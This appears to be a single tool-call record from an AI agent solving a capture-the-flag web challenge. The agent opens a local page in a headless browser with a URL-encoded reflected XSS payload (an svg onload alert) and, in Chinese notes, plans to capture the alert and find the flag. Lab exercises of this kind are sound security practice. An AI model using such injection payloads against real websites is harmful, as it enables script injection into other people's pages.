# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 打开含XSS Payload的目标页面并自动触发onload事件","directly_call_identifier":"open_xss_payload_page","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","timeout":15,"url":"http://127.0.0.1:32809/page?name=%22%3E%3Csvg/onload=alert(/XSS/)%3E"},"next_movements":[{"content":"通过JS eval捕获alert弹窗内容、检查DOM中flag字符串并截图固化证据","id":"browser_capture_alert_and_flag","op":"add"}]}
```

